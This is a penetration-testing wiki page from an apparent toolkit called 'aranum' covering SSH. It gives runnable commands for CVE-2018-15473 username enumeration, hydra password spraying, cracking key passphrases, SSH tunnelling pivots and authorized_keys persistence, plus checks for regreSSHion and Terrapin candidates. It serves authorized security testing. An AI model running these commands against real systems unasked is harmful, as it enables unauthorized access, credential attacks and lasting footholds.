---
service: ssh
title: SSH
ports: 22
aliases: openssh, dropbear, sshd
---

# SSH — quick wins

**When you see it:** 22/tcp open (or non-standard port), banner shows OpenSSH version →
note the version immediately: OpenSSH `<7.7` (the aranum dispatcher's exact condition —
7.7 itself is not flagged) is user-enumerable, and weak algorithm support (flagged by
ssh-audit) narrows the attack surface.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to or change state
> on the target. Password spraying risks account lockout — confirm lockout policy first.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-ssh.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-ssh.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `22`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nxc`
- `ssh`

### Phase catalog

- **1 / discovery** — Banner and auth-method discovery
- **2 / enumeration** — Key-only / auth posture checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nc -nv H 22                                        # raw banner (OpenSSH_X.Y)
ssh-audit H                                        # algorithms, ciphers, CVEs, Terrapin flag
ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o PreferredAuthentications=none USER@H 2>&1 | grep -i 'authentication methods'
nmap -Pn -p22 --script ssh-auth-methods,ssh-hostkey H
```

## Quick wins

### Username enumeration — CVE-2018-15473
```sh
# Python PoC (OpenSSH 2.3 – 7.7):
python3 ssh-username-enum.py --port 22 H --userList WORDLIST
# or Metasploit:
msf> use auxiliary/scanner/ssh/ssh_enumusers
msf> set RHOSTS H; set USER_FILE WORDLIST; run
```
*Why:* OpenSSH `<7.7` responds differently to valid vs invalid usernames during public-key
auth due to a timing/parsing difference in `SSH_MSG_USERAUTH_REQUEST` handling — the aranum
dispatcher's gate is strictly `<7.7`, so 7.7 itself is assessed manually and the wiki's
older "≤7.7" / "pre-7.7" phrasing should not be read as a safety claim about 7.7.
Confirmed valid usernames feed directly into password spray or key search. CVE-2018-15473.
Calibrate the timing probe against a known-valid and a known-invalid user before trusting
the per-username verdict — the signal is relative, not absolute.

### Password spray (lockout caution)
```sh
hydra -L USERS_FILE -P WORDLIST -t 4 -W 3 ssh://H
# or: nxc ssh H -u USERS_FILE -p WORDLIST --no-bruteforce
```
*Why:* SSH often accepts password auth (check `auth_methods` triage output). `-t 4`/`-W 3`
slows the rate. **Check lockout policy before running** — many systems lock after 3–5
failures. Target accounts you already know exist (from user enum above).

### Weak / crackable private key
```sh
# Find exposed key material:
ssh-keyscan H                                    # grab host public key
grep -r "BEGIN.*PRIVATE KEY" /found/path/        # look for leaked private keys

# Crack passphrase-protected key:
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
john --wordlist=WORDLIST id_rsa.hash
hashcat -m 22921 id_rsa.hash WORDLIST             # hashcat RSA-4096 mode varies
ssh -i id_rsa USER@H
```
*Why:* keys found in repos, backup files, or `.ssh/` during file-share/FTP access often
have weak or no passphrases. `ssh2john` extracts the hash; john/hashcat cracks it offline.

### ssh-audit — flag weak algos and Terrapin
```sh
ssh-audit H
ssh-audit -p PORT H                              # non-default port
```
*Why:* reports deprecated KEX (diffie-hellman-group1), weak MACs (MD5/96-bit),
cipher-only modes, and Terrapin (CVE-2023-48795, requires on-path MitM to exploit).
Copy the `ssh-audit` JSON output — it forms the evidence base for algorithm-hardening
findings. When `ssh-audit` is unavailable or silent, the aranum dispatcher falls back
to a heuristic and flags every parsed OpenSSH version below 9.6 as a Terrapin
candidate; that's a **candidate**, not a confirmation, and it still requires proving
chacha20-poly1305 or CBC-with-encrypt-then-MAC is actually offered on the wire.

### CVE-2024-6387 (regreSSHion) candidate triage
```sh
# dispatcher candidate windows: OpenSSH <4.4p1, and 8.5p1 — <9.8p1.
# Banner alone is insufficient — distros backport.
dpkg -s openssh-server 2>/dev/null | grep -E '^(Version|Package):'
rpm -qi openssh-server 2>/dev/null | grep -E '^(Version|Release)'
apt changelog openssh-server 2>/dev/null | head -40
```
*Why:* The aranum dispatcher flags CVE-2024-6387 candidates when the parsed
`OpenSSH_<v>` falls in `<4.4p1` or `8.5p1..<9.8p1`. The banner is diagnostic only —
Debian/Ubuntu/RHEL ship backported fixes under the same banner version, so an
`openssh-server-8.8p1-X.Y.el9` may already carry the patch. Identify the exact
distro package revision and check the vendor advisory before treating a banner-level
candidate as vulnerable. For Terrapin candidates derived solely from
`OpenSSH <9.6`, confirm the client/server actually offers chacha20-poly1305 or
CBC-EtM before moving on.

### Local port forward (reach internal service)
```sh
ssh -L LPORT:INTERNAL_H:IPORT USER@H -N -f
# then: curl http://127.0.0.1:LPORT/
```
*Why:* once you have SSH creds or a key, `-L` tunnels an internal-only service
(e.g., 127.0.0.1:8080 on the target) to your LPORT. `-N -f` daemonises without a shell.

### Remote port forward (callback through NAT)
```sh
ssh -R ATT_PORT:127.0.0.1:ATT_PORT USER@H -N
```
*Why:* useful when the target cannot reach you directly; the target initiates the SSH
connection outbound, and you connect to ATT_PORT on your box.

### Dynamic SOCKS proxy (full pivot)
```sh
ssh -D 1080 USER@H -N -f
proxychains nmap -Pn -sT -p 22,80,443 INTERNAL_TARGET
```
*Why:* `-D` turns the SSH tunnel into a SOCKS5 proxy for your whole toolchain;
`proxychains` routes any tool through it to reach hosts that only H can see.

### authorized_keys persistence ✏️
```sh
# From attacker box — requires write access to target user's home:
ssh-keygen -t ed25519 -f ./pivot_key -N ''
cat pivot_key.pub | ssh USER@H "mkdir -p ~/.ssh && cat >> ~/.ssh/authorized_keys"
ssh -i pivot_key USER@H
```
*Why:* adds your public key to the target user's `authorized_keys` for persistent
key-based access. **Clean up during debrief**: remove the added line.

## aranum helpers
- `aranumtoolkit/network/enum-ssh.sh` — runs in two phases.
  **Phase 1 (always):** banner grab via `ssh -v` against the port, `ssh-audit`
  for algorithm/CVE inventory, and an auth-methods probe
  (`PreferredAuthentications=none`) to discover whether password, publickey
  or keyboard-interactive is offered. The banner is parsed into an
  `OpenSSH_<ver>` family and compared against three gates:
  `<7.7` (CVE-2018-15473 candidate), `<4.4p1` or `8.5p1..<9.8p1`
  (CVE-2024-6387 candidate), and `<9.6` (Terrapin candidate when ssh-audit
  can't confirm). Each match is written as a candidate hint in
  `_hints.txt`, not a confirmed finding.
  **Phase 2 (gated on ENUM_USER + ENUM_PASS):** if credentials are
  supplied, the dispatcher shells out to `nxc` / `netexec` for a batched
  cred-check, and separately probes whether the server refuses password
  auth outright (key-only configuration). ENUM_USER defaults to `root`
  when unset — if you don't want the probe to drive a `root` login
  attempt, export an explicit `ENUM_USER`. Both variables must be set for
  nxc to run; a password-less or user-less invocation is a no-op in
  phase 2.
  **External tools:** `ssh`, `ssh-audit` (optional), `nxc`/`netexec`
  (optional, for phase 2). The auto-generated capabilities block below
  only lists `host` and `nc` because those are the direct shell
  invocations the sync script captures; the actual external surface is
  wider, so prefer this list when deciding which binaries to make
  available.
- `standalones/linux/` — post-access privilege-escalation helpers once you have a shell
  (sudo enum, SUID, cron, capabilities, etc.).

## Gotchas
- `PasswordAuthentication no` is increasingly the default on modern distros; check
  `auth_methods` output — if `publickey` only, pivot to key hunting rather than spraying.
- Fail2ban / MaxAuthTries (default 6) will lock you out quickly; throttle aggressively
  and use `-t 1` if lockout policy is unknown.
- Non-default ports (2222, 2200, etc.) are common on internet-facing boxes — rescan with
  `-sV` if nmap shows port 22 closed but SSH is expected.
- Terrapin (CVE-2023-48795) requires an active MitM position on the connection; it is a
  note-worthy finding but not a standalone quick win.
- ssh-audit may not be installed; `pip3 install ssh-audit` or use the GitHub release.

## Sources
- HackTricks `pentesting-ssh`; Hackviser SSH; Exploit-DB 45233 / 45939 (CVE-2018-15473);
  CVE-2023-48795 (Terrapin, Pentest Partners); GTFOBins ssh (port forward abuse).

<!-- rev10:capabilities:start -->
<!-- synced from enum-ssh.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--help`
- `--port`
- `--targets`
- `--verbose`

### External tools used

`host`, `nc`

### CVEs / KB references

- [CVE-2018-15473](https://nvd.nist.gov/vuln/detail/CVE-2018-15473)
- [CVE-2023-48795](https://nvd.nist.gov/vuln/detail/CVE-2023-48795)
- [CVE-2024-6387](https://nvd.nist.gov/vuln/detail/CVE-2024-6387)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-ssh.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `linuxserver/openssh-server:latest`

**Wire-protocol surface:** linuxserver/openssh-server serves OpenSSH on 2222/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `5.27s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

